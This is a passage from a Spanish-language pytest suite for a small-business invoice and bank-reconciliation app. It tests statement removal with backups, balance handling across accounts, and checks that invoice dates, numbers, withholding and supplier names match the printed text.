        threading.Thread(target=self.s.serve_forever, daemon=True).start()

    def pedir(self, metodo, ruta, cuerpo=None, **cabeceras):
        import http.client

        c = http.client.HTTPConnection("127.0.0.1", self.s.server_port, timeout=60)
        c.request(metodo, ruta, cuerpo if isinstance(cuerpo, (bytes, type(None))) else json.dumps(cuerpo).encode(), {"X-Facturas": "1", **cabeceras})
        r = c.getresponse()
        crudo = r.read()
        c.close()
        return r.status, json.loads(crudo) if "json" in r.headers["Content-Type"] else crudo


@pytest.fixture
def pantalla(b):
    p = Pantalla(b)
    yield p
    p.s.shutdown()
    p.s.server_close()


def test_quitar_un_extracto_guarda_antes_una_copia(b, pantalla):
    """Con el extracto se va lo que una persona decidió sobre sus movimientos: la copia de antes lo tiene, y se puede volver a ella."""
    pantalla.pedir("POST", "/api/banco/extracto", SIN_SALDO.encode(), **{"X-Nombre": "febrero.csv"})
    v = pantalla.pedir("GET", "/api/banco")[1]
    m = next(m for m in v["movimientos"] if m["estado"] == "mirar")
    assert pantalla.pedir("POST", "/api/banco/no_lleva", {"id": m["id"], "gasto": ""})[0] == 200
    codigo, v = pantalla.pedir("POST", "/api/banco/quitar", {"id": v["extractos"][0]["id"]})
    assert codigo == 200 and not v["movimientos"] and not v["extractos"]
    ultima = copias.lista(b)[0]
    assert ultima["motivo"] == "antes de quitar un extracto del banco"
    copias.volver(b, ultima["id"])
    vuelve = {x["id"]: x["estado"] for x in pantalla.pedir("GET", "/api/banco")[1]["movimientos"]}
    assert vuelve[m["id"]] == "no_lleva"


def test_la_pantalla_pregunta_de_que_cuenta_es(b, pantalla):
    """En la pantalla: la duda llega con su texto y sin añadir nada, y se contesta volviendo a mandar el fichero."""
    assert pantalla.pedir("POST", "/api/banco/extracto", n43(), **{"X-Nombre": "febrero.n43"})[1]["hecho"]["nuevos"] == 3
    codigo, r = pantalla.pedir("POST", "/api/banco/extracto", SIN_SALDO.encode(), **{"X-Nombre": "febrero.csv"})
    assert codigo == 409 and r["duda"] == "cuenta" and "Si es la misma cuenta, no se repiten; si es otra cuenta, entran todos." in r["error"]
    assert len(pantalla.pedir("GET", "/api/banco")[1]["movimientos"]) == 3
    codigo, r = pantalla.pedir("POST", "/api/banco/extracto?misma=si", SIN_SALDO.encode(), **{"X-Nombre": "febrero.csv"})
    assert codigo == 200 and r["hecho"] == {"nuevos": 0, "repetidos": 3, "saltadas": 0}
    codigo, r = pantalla.pedir("POST", "/api/banco/extracto?misma=no", SIN_SALDO.encode(), **{"X-Nombre": "otra.csv"})
    assert codigo == 200 and r["hecho"]["nuevos"] == 3 and len(r["movimientos"]) == 6


# --- 8. El saldo con dos cuentas, y la casilla de saldo en blanco ---


def test_el_saldo_con_dos_cuentas_es_el_de_las_dos(b):
    """Con dos cuentas en el extracto, el saldo de «Tesorería» y la apertura de la contabilidad eran los de una sola."""
    from facturas.banco import Banco
    from facturas.partidas import llevar
    from facturas.tesoreria import prevision

    x = Banco(b)
    x.meter("febrero.n43", n43(("3333334444", 100000, [("260205", "1", 5000, "COMPRA"), ("260227", "2", 30000, "ABONO TPV")]),
                               ("5555556666", 2000000, [("260210", "1", 10000, "RECIBO PRESTAMO")])))
    assert x.saldo() == (21150.0, "2026-02-27")
    p = prevision(b, hoy=date(2026, 3, 1))
    assert p["saldo"] == 21150.0 and any("suma el de las 2 cuentas" in a and "19.900,00" in a for a in p["avisos"])
    assert not any("suma el de" in a for a in prevision(b, hoy=date(2026, 3, 1), a_mano={"saldo": "500", "fecha": "2026-02-28"})["avisos"])
    apertura = next(a for a in llevar(b, 2026)["asientos"] if a["fecha"] == "2026-01-01")
    assert [(l["cuenta"], l["debe"]) for l in apertura["apuntes"] if l["cuenta"].startswith("572")] == [("572", 21000.0)]


def test_una_casilla_de_saldo_en_blanco_no_es_un_saldo_de_cero(b):
    """Un apunte pendiente, con la casilla del saldo en blanco, se guardaba con saldo 0 y ese cero salía como el saldo del banco."""
    from facturas.banco import Banco
    from facturas.extracto import leer

    crudo = "Fecha;Concepto;Importe;Saldo\n27/02/2026;ABONO TPV;300,00;1.250,00\n27/02/2026;COMPRA PENDIENTE;-50,00;\n".encode()
    assert [m.get("saldo") for m in leer(crudo)[0]["movimientos"]] == [1250.0, None]
    x = Banco(b)
    x.meter("e.csv", crudo)
    assert x.saldo() == (1250.0, "2026-02-27")


# --- 9. El número de la factura como trozo de otra cifra, y lo que se cobra antes de la fecha de su factura ---


def _f(i, fecha, numero, total=100, nombre="Reformas Inventadas SL"):
    return {"id": i, "fecha": fecha, "nif": "B00000018", "nombre": nombre, "numero": numero, "total": total}


def _m(i, fecha, texto, importe=-100):
    return {"id": i, "fecha": fecha, "texto": texto, "importe": importe, "decision": None}


@pytest.mark.parametrize("texto, pasa", [
    ("ADEUDO RECIBO 20261015 GIMNASIO MUNICIPAL", False), ("TRANSF. INMEDIATA REF 000202610557 ALQUILER PLAZA", False),
    ("BIZUM ENVIADO 2026-10-21 JUAN", False), ("PAGO FRA 2026/10 GRACIAS", True), ("TRANSFERENCIA FRA.202610", True), ("FRA202610 OBRA", True)])
def test_el_numero_de_la_factura_no_es_un_trozo_de_otra_cifra(texto, pasa):
    """La factura «2026/10» se daba por nombrada en cualquier texto con «202610» dentro (una fecha, una referencia más larga) y, con el
    mismo importe, el cargo pasaba solo con ella."""
    from facturas.banco import emparejar

    s = emparejar([_m(1, "2026-10-16", texto)], [_f("a", "2026-10-01", "2026/10")])[0][1]
    assert (s["estado"], s.get("facturas")) == (("factura", {"a": 100}) if pasa else ("mirar", None))


def test_lo_que_se_cobra_cada_mes_antes_de_la_fecha_de_su_factura(b):
    """Una cuota que se cobra el día 1 con factura del día 5: cada cargo se iba con la factura del mes anterior, el primero se quedaba
    por mirar y la última factura sin pagar. Lo que se factura antes y se cobra a fin de mes sigue como estaba."""
    from facturas.banco import emparejar

    def casar(dia_factura, dia_cargo):
        facturas = [_f(f"f{n}", f"2026-{n:02d}-{dia_factura:02d}", f"A-{n}", 60.5) for n in (1, 2, 3)]
        cargos = [_m(n, f"2026-{n:02d}-{dia_cargo:02d}", "RECIBO REFORMAS INVENTADAS SL", -60.5) for n in (1, 2, 3)]
        sale, falta = emparejar(cargos, facturas)
        return {n: next(iter(sale[n].get("facturas") or [""])) for n in (1, 2, 3)}, [i for i, v in falta.items() if v]

    assert casar(5, 1) == ({1: "f1", 2: "f2", 3: "f3"}, [])
    assert casar(1, 28) == ({1: "f1", 2: "f2", 3: "f3"}, [])
    # si falta la primera factura, no se sabe: cada cargo con la anterior, como antes
    facturas = [_f(f"f{n}", f"2026-{n:02d}-01", f"A-{n}", 60.5) for n in (2, 3)]
    cargos = [_m(n, f"2026-{n:02d}-28", "RECIBO REFORMAS INVENTADAS SL", -60.5) for n in (1, 2, 3)]
    sale, _ = emparejar(cargos, facturas)
    assert [sale[n].get("facturas") for n in (1, 2, 3)] == [None, {"f2": 60.5}, {"f3": 60.5}]


# --- 17. Quitar un extracto que se pisa con otro ---


def test_quitar_un_extracto_no_se_lleva_lo_que_otro_tambien_traia(b):
    """Dos extractos que se pisan: al quitar el primero se iban también los movimientos que el segundo traía (y lo decidido sobre
    ellos), y el segundo se quedaba con un hueco en sus propias fechas."""
    from facturas.banco import Banco

    cab = "Fecha;Concepto;Importe\n"
    x = Banco(b)
    x.meter("enero-febrero.csv", (cab + "10/01/2026;RECIBO LUZ ENERO;-80,00\n05/02/2026;TGSS COTIZACION;-45,00\n12/02/2026;RECIBO ALQUILER LOCAL;-500,00\n").encode())
    assert x.meter("febrero.csv", (cab + "05/02/2026;TGSS COTIZACION;-45,00\n12/02/2026;RECIBO ALQUILER LOCAL;-500,00\n20/02/2026;RECIBO LUZ FEBRERO;-90,00\n").encode()) \
        == {"nuevos": 1, "repetidos": 2, "saltadas": 0}
    x.no_lleva(next(m["id"] for m in x.ver()["movimientos"] if "TGSS" in m["texto"]), "G45")
    primero, segundo = sorted(e["id"] for e in x.ver()["extractos"])
    x.quitar(primero)
    v = x.ver()
    assert sorted(m["texto"] for m in v["movimientos"]) == ["RECIBO ALQUILER LOCAL", "RECIBO LUZ FEBRERO", "TGSS COTIZACION"]
    assert next(m for m in v["movimientos"] if "TGSS" in m["texto"])["estado"] == "no_lleva"  # lo decidido sigue
    assert [(e["id"], e["movimientos"]) for e in v["extractos"]] == [(segundo, 3)]
    x.quitar(segundo)
    assert x.ver()["movimientos"] == [] and x.ver()["extractos"] == []


# --- 4. La misma factura en XML y en PDF, y el PDF que se llama como un XML de otra factura ---


def test_la_misma_factura_en_xml_y_en_pdf_con_el_numero_sin_la_serie(b):
    """La factura electrónica «L26-77» y su PDF con otro nombre, leído el número sin la serie («77»): pasaban las dos y contaba doble.
    Dos facturas distintas del mismo proveedor, el mismo día y por lo mismo, siguen pasando."""
    from facturas.ejemplo import LUZ
    from facturas.electronica import leer

    luz = leer(LUZ.encode())[0]["leido"]
    (b.carpeta / "facturae_L26_77.xsig").write_text(LUZ)
    b.meter_electronicas()
    meter(b, "Factura marzo luz", {**luz, "numero_factura": "77"}, "Luz Imaginaria SL  NIF B00000042\nFactura  Serie: L26   Número: 77   Fecha: 31/03/2026\n"
          "Cliente: Bar Inventado NIF 00000001R\nBase imponible 160,00  IVA 21% 33,60\nTOTAL 193,60 €")
    assert estados(b) == {"facturae_L26_77.xsig": ("sola", []), "Factura marzo luz.pdf": (
        "revisar", ["es la misma que «facturae_L26_77.xsig», que trae los datos escritos por el proveedor: aparta esta"])}
    # entre dos PDF: «F-0012» y «12» del mismo proveedor, el mismo día y por lo mismo; «F-0013» es otra
    otra = bandeja(b.carpeta.parent / "otra")
    meter(otra, "uno")
    meter(otra, "dos", {**BUENA, "numero_factura": "12"})
    meter(otra, "tres", {**BUENA, "numero_factura": "F-0013"}, TEXTO.replace("F-0012", "F-0013"))
    e = estados(otra)
    assert e["tres.pdf"] == ("sola", []) and e["uno.pdf"] == ("revisar", [
        "puede estar repetida: «dos.pdf» es del mismo proveedor, con la misma fecha y el mismo importe, y su número acaba igual"])
    assert e["dos.pdf"][0] == "revisar" and "puede estar repetida: «uno.pdf»" in e["dos.pdf"][1][-1]
    # y con un código pegado detrás, que unas veces se lee y otras no
    meter(otra, "cuatro", {**BUENA, "numero_factura": "F-0013-160930-001"}, TEXTO.replace("F-0012", "F-0013-160930-001"))
    assert estados(otra)["cuatro.pdf"] == ("revisar", [
        "puede estar repetida: «tres.pdf» es del mismo proveedor, con la misma fecha y el mismo importe, y su número empieza igual"])


def test_un_pdf_que_se_llama_como_un_xml_de_otra_factura_se_lee(b):
    """Un PDF con el nombre de una factura electrónica se daba por su copia sin mirarlo: si era otra factura, no se leía nunca ni
    contaba como pendiente. Con texto dentro, tiene que nombrar esa factura; el escaneo sin texto sigue dándose por su copia."""
    import shutil

    from facturas.ejemplo import LUZ

    if not shutil.which("pdftotext"):
        pytest.skip("sin pdftotext no se puede mirar dentro del PDF: se da por su copia, como antes")
    for nombre in ("marzo", "luz", "foto"):
        (b.carpeta / f"{nombre}.xml").write_text(LUZ.replace("<InvoiceNumber>77", f"<InvoiceNumber>{len(nombre)}7"))
    b.meter_electronicas()
    (b.carpeta / "marzo.pdf").write_bytes(pdf([(50, 700, 12, "Gestoría Inventada SL  NIF B00000067"), (50, 680, 12, "Factura G-31  Fecha 31/03/2026  Honorarios"),
                                               (50, 660, 12, "Base imponible 100,00  IVA 21% 21,00  TOTAL 121,00 EUR")]))
    (b.carpeta / "luz.pdf").write_bytes(pdf([(50, 700, 12, "Luz Imaginaria SL  NIF B-00000042  Factura serie L26 numero 37"), (50, 680, 12, "Fecha 31/03/2026  Cliente Bar Inventado"),
                                             (50, 660, 12, "Base imponible 160,00  IVA 21% 33,60  TOTAL 193,60 EUR")]))
    (b.carpeta / "foto.pdf").write_bytes(b"%PDF")  # sin texto: no se sabe
    assert [f.name for _, f in b.nuevas()] == ["marzo.pdf"] and b.con_gemela() == {"marzo", "luz", "foto"}


# --- 5. Lo que no se miraba en una factura leída: la fecha, a nombre de quién va y el signo de un abono ---

YO = "00000001R"


@pytest.fixture
def junio(monkeypatch):
    """El día de «hoy» para las fechas futuras: las pruebas no dependen del día en que se pasan."""
    from facturas import comprobar

    monkeypatch.setattr(comprobar, "hoy", lambda: "2026-06-30")


def test_una_fecha_futura_no_pasa_sola(b, junio):
    """La fecha de una factura leída no se comparaba con nada: una de dentro de un año (o de 2062) pasaba sola. En la electrónica y al
    aprobar a mano ya se avisaba."""
    from facturas.comprobar import motivos

    assert motivos(BUENA, TEXTO, YO) == [] and motivos({**BUENA, "fecha": "2026-06-30"}, TEXTO.replace("03/02", "30/06"), YO) == []
    assert motivos({**BUENA, "fecha": "2026-07-01"}, TEXTO, YO) == ["la fecha es futura"] == motivos({**BUENA, "fecha": "2062-02-03"}, TEXTO, YO)
    meter(b, "de julio", {**BUENA, "fecha": "2026-07-01"})
    assert estados(b) == {"de julio.pdf": ("revisar", ["la fecha es futura"])}


def test_la_fecha_tiene_que_estar_escrita_en_la_factura(b, junio, pantalla):
    """La única casilla que no se buscaba en el texto. Un modelo pequeño leyó «1.10.26» como el 26-oct-2024 y otra con una fecha que no
    estaba en ninguna parte, y esa pasaba sola: al trimestre que no era. Con el día y el mes al revés, tampoco."""
    from facturas.comprobar import FECHA_NO_SALE, campo, fecha_impresa, motivos

    for escrita in ("03/02/2026", "3.2.26", "03 - 02 - 2026", "2026-02-03", "3 de febrero de 2026", "3 de febrer del 2026", "03-FEB-26", "3 feb. 2026", "February 3rd, 2026", "3. Februar 2026",
                    "3 février 2026", "3 de fevereiro de 2026", "Fecha:03/02/2026Hora:10", "20260203", "03  02  2026"):
        assert fecha_impresa("2026-02-03", f"Girona, {escrita} F-0012"), escrita
        assert motivos(BUENA, TEXTO.replace("03/02/2026", escrita), YO) == [], escrita
    for otra in ("02/03/2026", "13/02/2026", "03/02/2025", "3 de marzo de 2026", "103/02/2026", "03/02/20261", "3 de febrero", "", "N.º 1030220261"):
        assert not fecha_impresa("2026-02-03", otra), otra
    assert fecha_impresa("2026-04-02", "2 d'abril de 2026") and fecha_impresa("2026-10-01", "1.10.26") and not fecha_impresa("2024-10-26", "1.10.26")
    assert motivos({**BUENA, "fecha": "2026-03-02"}, TEXTO, YO) == [FECHA_NO_SALE]
    # la del vencimiento está escrita, pero no es la de la factura; con el mismo día en los dos sitios, vale
    vence = TEXTO + "\nFecha de vencimiento: 05/03/2026\nForma de pago: recibo. Fecha de cargo 5 de marzo de 2026"
    m, = motivos({**BUENA, "fecha": "2026-03-05"}, vence, YO)
    assert m == "la fecha leída es la que pone junto a «vencimiento»: mira cuál es la de la factura" and campo(m) == "fecha" and motivos(BUENA, vence, YO) == []
    assert motivos(BUENA, TEXTO + "\nVto. 03/02/2026", YO) == []
    # de un escaneo no se pide: para eso están las dos lecturas; que las dos cojan la del vencimiento, sí se nota
    assert FECHA_NO_SALE not in motivos({**BUENA, "fecha": "2026-03-02"}, TEXTO, YO, visto=True, contraste={**BUENA, "fecha": "2026-03-02"})
    dos = {**BUENA, "fecha": "2026-03-05"}
    assert m in motivos(dos, vence, YO, visto=True, contraste=dos) and m not in motivos(BUENA, vence, YO, visto=True, contraste=BUENA)
    # y a quien la escribe a mano se le dice antes de darla por buena
    clave = meter(b, "al reves", {**BUENA, "fecha": "2026-03-02"})
    assert estados(b) == {"al reves.pdf": ("revisar", [FECHA_NO_SALE])}
    codigo, r = pantalla.pedir("POST", "/api/aprobar", {"id": clave, "datos": {**BUENA, "fecha": "2026-03-02"}})
    assert codigo == 409 and r["avisos"] == [{"texto": FECHA_NO_SALE, "campo": "fecha"}]
    assert pantalla.pedir("POST", "/api/aprobar", {"id": clave, "datos": BUENA})[0] == 200


def test_el_numero_de_un_albaran_no_es_el_de_la_factura(junio):
    """Un número que está en el papel vale… si es el de la factura: el del albarán, el pedido o el contrato pasaba solo."""
    from facturas.comprobar import campo, motivos

    texto = TEXTO + "\nAlbarán n.º 4471 de 01/02/2026   Su pedido: P-88\nN.º de cliente 90210"
    for numero, cosa in (("4471", "albarán"), ("P-88", "pedido"), ("90210", "cliente")):
        m, = motivos({**BUENA, "numero_factura": numero}, texto, YO)
        assert m == f"el número leído es el que pone junto a «{cosa}»: mira cuál es el de la factura" and campo(m) == "numero_factura"
    assert motivos(BUENA, texto, YO) == [] == motivos(BUENA, TEXTO + "\nReferencia: F-0012   Albarán F-0012", YO)
    assert motivos({**BUENA, "numero_factura": "7781"}, TEXTO.replace("F-0012", "7781") + "\nCliente 7781", YO) == []


TABLA = """Ejemplo SL NIF B12345674
Número            Fecha                      N.º cliente    Vencimiento
{:<18}{:<27}{:<15}{}
Cliente: Bar Inventado NIF 00000001R
Base 1.000,00 IVA 10% 100,00
TOTAL 1.100,00 €"""


def test_en_una_tabla_manda_lo_que_hay_encima_de_cada_columna(junio):
    """El rótulo no está siempre delante: en una tabla está encima. El número del cliente y la fecha del vencimiento pasaban solos."""
    from facturas.comprobar import motivos, rotulo

    for fecha, vence in (("03/02/2026", "05/03/2026"), ("3 de febrero de 2026", "5 de marzo de 2026")):
        t = TABLA.format("F-0012", fecha, "00713", vence)
        assert [rotulo(t, t.index(x), t.index(x) + len(x)) for x in ("F-0012", fecha, "00713", vence)] == ["Número", "Fecha", "N.º cliente", "Vencimiento"]
        assert motivos(BUENA, t, YO) == []
        assert motivos({**BUENA, "numero_factura": "00713"}, t, YO) == ["el número leído es el que pone junto a «cliente»: mira cuál es el de la factura"]
        assert motivos({**BUENA, "fecha": "2026-03-05"}, t, YO) == ["la fecha leída es la que pone junto a «vencimiento»: mira cuál es la de la factura"]
    # un rótulo partido en dos renglones se lee entero: esta es la de la factura y la de la entrega, las dos
    partido = TEXTO.replace("fecha 03/02/2026", "\nFecha de la factura/Fecha\nde la entrega                  03.02.2026")
    assert motivos(BUENA, partido, YO) == [] and motivos(BUENA, partido.replace("Fecha de la factura/Fecha", "Fecha"), YO) == [
        "la fecha leída es la que pone junto a «entrega»: mira cuál es la de la factura"]


def test_lo_que_ya_se_dio_por_bueno_de_un_proveedor_no_se_pregunta_siempre(b, junio):
    """Hay quien solo pone la fecha, o el número, junto a «albarán»: la primera la mira una persona, y con eso basta para las demás."""
    suyo = "Ejemplo SL NIF B12345674\nFactura\nAlbarán n.º {}   Fecha albarán {}\nCliente: Bar Inventado NIF 00000001R\nBase 1.000,00 IVA 10% 100,00\nTOTAL 1.100,00 €"
    uno = meter(b, "uno", BUENA, suyo.format("F-0012", "03/02/2026"))
    assert estados(b)["uno.pdf"] == ("revisar", ["el número leído es el que pone junto a «albarán»: mira cuál es el de la factura",
                                                 "la fecha leída es la que pone junto a «albarán»: mira cuál es la de la factura"])
    b.decidir(uno, "aprobada", BUENA)
    meter(b, "dos", {**BUENA, "numero_factura": "F-0013", "fecha": "2026-03-04"}, suyo.format("F-0013", "04/03/2026"))
    assert estados(b)["dos.pdf"] == ("sola", [])
    # otra cosa que esa sí se pregunta
    meter(b, "tres", {**BUENA, "numero_factura": "F-0014", "fecha": "2026-05-05"}, suyo.format("F-0014", "04/04/2026") + "\nVencimiento 05/05/2026")
    assert estados(b)["tres.pdf"] == ("revisar", ["la fecha leída es la que pone junto a «vencimiento»: mira cuál es la de la factura"])


def test_el_numero_entero_y_no_un_trozo(junio):
    """«F-001» y «0012» están dentro de «F-0012»: el número se daba por visto en cualquier trozo de cualquier cosa, y pasaba solo."""
    from facturas.comprobar import campo, motivos

    for escrito, leido in (("F-0012", "F-001"), ("F-0012", "0012"), ("2026/00123", "2026"), ("2026/00123", "00123"), ("A26000123", "26000123"), ("31 004517", "004517"), ("FV26-88", "88")):
        t = TEXTO.replace("F-0012", escrito) + "\nBarcelona, 3 de febrero de 2026"
        m, = motivos({**BUENA, "numero_factura": leido}, t, YO)
        assert m == f"el número está a medias: en la factura pone «{escrito}»" and campo(m) == "numero_factura", leido
        assert motivos({**BUENA, "numero_factura": escrito}, t, YO) == [], escrito
    # escrito de otra manera, o con las palabras de al lado pegadas, es el mismo; y hay quien numera solo con letras
    for escrito, leido in (("F - 0012", "F-0012"), ("31      004517", "31 004517"), ("envíoF24-77Fecha", "F24-77"), ("Fra.0012", "0012"), ("0-0012", "0-0012"), ("0012", "12"), ("Nº0012", "0012"),
                           ("XMQKBYFVR", "XMQKBYFVR")):
        assert motivos({**BUENA, "numero_factura": leido}, TEXTO.replace("F-0012", escrito), YO) == [], escrito
    # unos céntimos o la serie sola no son un número
    assert motivos({**BUENA, "numero_factura": "11"}, TEXTO.replace("F-0012", "116") + "\nPortes 11,58", YO) == ["el número está a medias: en la factura pone «116»"]
    assert motivos({**BUENA, "numero_factura": "F"}, TEXTO, YO) == ["el número de factura está a medias o es una dirección"]
    # ni lo que sale de juntar el final de un importe y el principio del de al lado, ni el día de una fecha con palabras
    junto = TEXTO.replace("F-0012", "5903") + "\nImporte bruto  % Ret.  Retención\n1.100,00  15,00  3,01"
    assert motivos({**BUENA, "numero_factura": "5003"}, junto, YO) == ["el número de factura no aparece tal cual"] and motivos({**BUENA, "numero_factura": "5903"}, junto, YO) == []
    dia = TEXTO.replace("F-0012", "212/26") + "\nFecha factura   26 de abril de 2026"
    assert motivos({**BUENA, "numero_factura": "26"}, dia, YO) == ["el número está a medias: en la factura pone «212/26»"]
    # ni el folio del Registro Mercantil: ni «0045» está entero en «folio 45», ni ese 45 es el de la factura
    folio = TEXTO.replace("F-0012", "F-0045") + "\nInscrita en el Registro Mercantil de Girona, tomo 123, folio 45"
    for leido in ("0045", "45"):
        assert motivos({**BUENA, "numero_factura": leido}, folio, YO) == ["el número está a medias: en la factura pone «F-0045»"], leido
    assert motivos({**BUENA, "numero_factura": "45"}, folio.replace("Factura F-0045", "Factura"), YO) == ["el número leído es el que pone junto a «tomo»: mira cuál es el de la factura"]
    assert motivos({**BUENA, "numero_factura": "F-0045"}, folio, YO) == [] == motivos({**BUENA, "numero_factura": "45"}, folio.replace("F-0045", "0045"), YO)
    # ni un tanto por ciento: el «10 %» del IVA no dice que la 104 sea la 10
    tanto = TEXTO.replace("F-0012", "104") + "\nIVA 10 %   100,00"
    assert motivos({**BUENA, "numero_factura": "10"}, tanto, YO) == ["el número está a medias: en la factura pone «104»"] and motivos({**BUENA, "numero_factura": "104"}, tanto, YO) == []
    # con la serie delante y ceros («68 00» y «6800» salen los dos de «68 006800»), o un «1» suelto en otra parte cuando la factura es la «1/26»
    for escrito, leido in (("68 006800", "006800"), ("14 000040", "000040"), ("1/26", "1")):
        t = TEXTO.replace("Factura F-0012 fecha", f"C/ Nova 1, 17002 Girona     Nº Factura  {escrito}\nFecha factura") + "\nMaterial      1      1.000,00"
        assert motivos({**BUENA, "numero_factura": leido}, t, YO) == [f"el número está a medias: en la factura pone «{escrito}»"], escrito
        assert motivos({**BUENA, "numero_factura": escrito}, t, YO) == [], escrito
    partido = TEXTO.replace("F-0012", "FV-2026-\n   00123")  # uno que no cabe en su columna sigue en el renglón de abajo
    assert motivos({**BUENA, "numero_factura": "FV-2026-00123"}, partido, YO) == []


def test_lo_que_dice_la_factura_y_no_se_ha_leido(b, junio, pantalla):
    """Cuentas que cuadran y aun así falta algo que está escrito: la retención (el 111 o el 115 salía sin ella), un total mayor (lo leído era un
    albarán), y unos importes que no son euros. También se le dice a quien la da por buena a mano."""
    from facturas.comprobar import campo, motivos

    gestoria = {**BUENA, "iva": [{"tipo": 21, "base": 1000, "cuota": 210}], "total": 1210}
    base = "Ejemplo SL NIF B12345674\nFactura F-0012 Fecha 03/02/2026\nCliente: Bar Inventado NIF 00000001R\nBase imponible 1.000,00\nIVA 21 % 210,00\n"
    for pie in ("Total factura 1.210,00\nRetención IRPF 15 %   -150,00\nTotal a pagar 1.060,00", "I.R.P.F. (15 %) 150,00\nTOTAL 1.060,00   Bruto 1.210,00",
                "Bruto        % Ret.     Retención     Líquido\n1.210,00     15,00      150,00        1.060,00"):
        m, = motivos(gestoria, base + pie, YO)
        assert m == "la factura lleva una retención de 150,00 € que no se ha leído" and campo(m) == "retencion", pie
        assert motivos({**gestoria, "retencion": 150, "total": 1060}, base + pie, YO) == [], pie
    for pie in ("Total 1.210,00\nFactura sin retención de IRPF", "Retención IRPF 0 %  0,00\nTOTAL 1.210,00", "TOTAL 1.210,00\nEl 15 % de 1.000,00 son 150,00"):
        assert motivos(gestoria, base + pie, YO) == [], pie
    # un albarán de la factura, con sus cuentas bien hechas
    dos = base.replace("Base imponible", "Albarán 1   100,00\nAlbarán 2   900,00\nBase imponible") + "Total factura 1.210,00"
    assert motivos(gestoria, dos, YO) == []
    m, = motivos({**BUENA, "iva": [{"tipo": 21, "base": 100, "cuota": 21}], "total": 121}, dos + "\nAlbarán 1 con IVA 21,00 121,00", YO)
    assert m == "en la factura hay un total mayor, de 1.210,00 €: mira si lo leído es solo una parte" and campo(m) == "total"
    # en dólares; el «$» detrás del número es de una letra que saca así el «€»
    dolares = base.replace("1.000,00", "$1,000.00").replace("210,00", "$210.00") + "Total $1,210.00"
    assert motivos(gestoria, dolares, YO) == ["los importes no están en euros («$»): pásalos al cambio oficial de ese día"]
    assert motivos(gestoria, base + "Total 1.210,00 USD", YO)[-1].startswith("los importes no están en euros («USD»)")
    assert motivos(gestoria, base + "Total 1.210,00 $", YO) == [] == motivos(gestoria, base + "Total 1.210,00 € (1,300.00 USD)", YO)
    # y al darla por buena a mano
    clave = meter(b, "gestoria", gestoria, base + "Retención IRPF 15 %   -150,00\nTotal factura 1.210,00")
    codigo, r = pantalla.pedir("POST", "/api/aprobar", {"id": clave, "datos": gestoria})
    assert codigo == 409 and [x["campo"] for x in r["avisos"]] == ["retencion"]
    assert pantalla.pedir("POST", "/api/aprobar", {"id": clave, "datos": {**gestoria, "retencion": 150, "total": 1060}})[0] == 200


def test_de_proveedor_el_nombre_del_negocio(b, junio, pantalla):
    """El cliente también está en la factura, y un modelo pequeño lo ponía de proveedor: con el NIF bueno pasaba sola, y al libro y al 347 iba
    con el nombre del propio negocio. De un proveedor conocido se pone el suyo."""
    from facturas.comprobar import campo, motivos
    from facturas.fichas import es_el_propio

    assert es_el_propio("BAR INVENTADO", "Bar Inventado (NIF 00000001R)") and es_el_propio("Bar Inventado de José", "Bar Inventado") and not es_el_propio("Bar", "Bar Inventado")
    assert not es_el_propio("José García Pérez", "José García López") and not es_el_propio("Ejemplo SL", "") and not es_el_propio("", "Bar Inventado")
    m, = motivos({**BUENA, "emisor": "Bar Inventado"}, TEXTO, YO, propio="Bar Inventado")
    assert m == "ha tomado tu nombre como proveedor" and campo(m) == "emisor"
    assert motivos({**BUENA, "emisor": " "}, TEXTO, YO) == ["falta el proveedor"]
    clave = meter(b, "una", {**BUENA, "emisor": "Bar Inventado, S.L."})
    assert estados(b) == {"una.pdf": ("revisar", ["ha tomado tu nombre como proveedor"])}
    codigo, r = pantalla.pedir("POST", "/api/aprobar", {"id": clave, "datos": {**BUENA, "emisor": "Bar Inventado"}})
    assert codigo == 409 and r["avisos"] == [{"texto": "ese nombre es el tuyo, no el del proveedor", "campo": "emisor"}]
    assert pantalla.pedir("POST", "/api/aprobar", {"id": clave, "datos": BUENA})[0] == 200
    for n, nombre in ((3, "Bar Inventado"), (4, "")):
        meter(b, f"otra {n}", {**BUENA, "emisor": nombre, "numero_factura": f"F-001{n}"}, TEXTO.replace("F-0012", f"F-001{n}"))
    assert {x["fichero"]: (x["estado"], x["datos"]["emisor"]) for x in b.todas()} == {
        "una.pdf": ("aprobada", "Ejemplo SL"), "otra 3.pdf": ("sola", "Ejemplo SL"), "otra 4.pdf": ("sola", "Ejemplo SL")}


def test_el_nif_de_un_proveedor_conocido_con_el_nombre_de_otro(b, junio, pantalla):
    """Un modelo leía bien el NIF y ponía de proveedor a otra empresa que sale en la factura (quien la trae, el propio negocio con el nombre de su rótulo): de un proveedor conocido pasaba
    sola, y al libro iba con ese nombre. O está mal el nombre o lo está el NIF, y no se sabe cuál: lo dice una persona, una vez."""
    from facturas.comprobar import campo
    from facturas.cuentas import presentar
    from facturas.propuestas import Propuestas

    def otra(n, nombre, **mas):
        d = {**BUENA, "emisor": nombre, "numero_factura": f"F-{n}"}
        return meter(b, n, d, TEXTO.replace("F-0012", f"F-{n}") + "\nTransporte: Portes Imaginarios SL", **({"contraste": d} if mas else {}), **mas)
    otra("0011", "Portes Imaginarios SL")  # todavía no se le conoce, y pasa: con el trimestre presentado, así se queda
    presentar(b, 2026, 1)
    pantalla.pedir("POST", "/api/aprobar", {"id": meter(b, "una"), "datos": BUENA})
    clave = otra("0013", "Portes Imaginarios SL")
    for n, nombre in (("0014", "EJEMPLO, S.L."), ("0015", "Ejenplo SL"), ("0016", "Ejemplo SL Calle Inventada, 3")):
        otra(n, nombre)
    otra("0017", "Portes Imaginarios SL", escaneo=True)  # las dos lecturas de un escaneo se equivocan igual
    duda = "con ese NIF has aprobado facturas de «Ejemplo SL», y aquí pone otro nombre: mira de quién es"
    assert campo(duda) == "emisor" and estados(b) == {
        "una.pdf": ("aprobada", []), "0011.pdf": ("sola", []), "0013.pdf": ("revisar", [duda]), "0014.pdf": ("sola", []), "0015.pdf": ("sola", []), "0016.pdf": ("sola", []),
        "0017.pdf": ("revisar", [duda])}
    # también al escribir a mano el NIF de un proveedor conocido, y al agente que propone aprobarla
    codigo, r = pantalla.pedir("POST", "/api/aprobar", {"id": meter(b, "nueva", {**BUENA, "emisor": "Otra Inventada SL", "nif_emisor": "A00000018"}), "datos": {**BUENA, "emisor": "Otra Inventada SL"}})
    assert codigo == 409 and {"texto": duda, "campo": "emisor"} in r["avisos"]
    assert duda in Propuestas(b).proponer("factura_aprobar", clave, {"datos": {}}, "Los datos salen de la factura", "agente")["avisos"]
    # si es que también se llama así, se dice una vez
